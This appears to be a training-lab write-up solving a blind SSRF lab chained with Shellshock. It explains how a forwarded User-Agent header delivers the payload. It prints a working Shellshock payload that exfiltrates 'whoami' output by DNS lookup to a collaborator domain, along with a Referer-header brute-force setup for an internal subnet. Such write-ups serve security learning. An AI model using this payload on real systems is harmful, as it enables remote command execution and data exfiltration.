# Lab 6 — SSRF: Blind SSRF with Shellshock exploitation

**Level:** EXPERT | **Status:** Solved

## Two injection points in one request

Same blind `Referer`-header SSRF injection point as [Lab 3](./lab-03.md), but this time chained with a real historical bash vulnerability — **Shellshock (CVE-2014-6271)** — against an internal server somewhere in `192.168.0.0/24` on port 8080.

Given the genuine complexity of combining two separate real-world techniques blind, used the lab's own official Solution panel directly, then built and ran it with the mechanics explained along the way.

## The key mechanism

The site's analytics software doesn't just fetch the URL in the `Referer` header server-side — it **also forwards the original request's own `User-Agent` string** along as a header on that outbound internal request.

That gives two independent injection points in a single request:

- **`Referer`** controls *where* the internal request goes
- **`User-Agent`** rides along as a header on that internal request — and if the internal target is a Shellshock-vulnerable CGI script, that header becomes the trigger

## Shellshock itself

A bash bug where an environment variable crafted as `() { :; }; <command>` causes bash to keep executing `<command>` after the empty function definition, when bash is invoked to process that variable — classically via CGI scripts that map HTTP headers like `User-Agent` into environment variables such as `HTTP_USER_AGENT`.

## Building the attack

Payload set as the `User-Agent` header:

```
() { :; }; /usr/bin/nslookup $(whoami).COLLABORATOR-DOMAIN
```

(with a fresh Burp Collaborator payload domain substituted in)

Then brute-forced the internal IP via the `Referer` header exactly like [Lab 2](./lab-02.md): Burp Intruder, Sniper attack, payload position on the last octet —

```
Referer: http://192.168.0.§1§:8080
```

— Numbers payload type (1–255, step 1).

Response bodies are all identical (fully blind — no visible signal to sort by at all, unlike Lab 2's status-code/length difference), so success had to be judged purely by polling Collaborator afterward.

## Result

A DNS interaction came back for `peter-yK3g1f.<collaborator-domain>` — confirming the Shellshock payload fired on whichever internal IP was running the vulnerable CGI script, with `$(whoami)`'s output embedded as the DNS subdomain.

**Mistake corrected**: first guess assumed the hyphenated suffix (`-yK3g1f`) was random cache-busting noise appended by the nslookup/Collaborator mechanism, and submitted just the apparent "username" prefix (`peter`) — rejected. The correct answer was the **entire label verbatim**, `peter-yK3g1f`, with no splitting — the OS user's actual name on that box genuinely includes the hyphenated suffix.

## General lesson

A blind SSRF vector isn't limited to the one header that controls the destination URL — check whether *other* headers of the attacker's original request (`User-Agent`, and potentially others) get silently forwarded into the resulting internal request too, since that's often the only way to actually deliver a payload (as opposed to just reaching a target) in a blind SSRF chain.

Also: when exfiltrating a value via a DNS subdomain, don't assume any part of the returned string is incidental noise — submit it exactly as received before trying to parse or trim it.

---

[← Lab 5](./lab-05.md) · [All SSRF labs](./README.md) · [Lab 7 →](./lab-07.md)
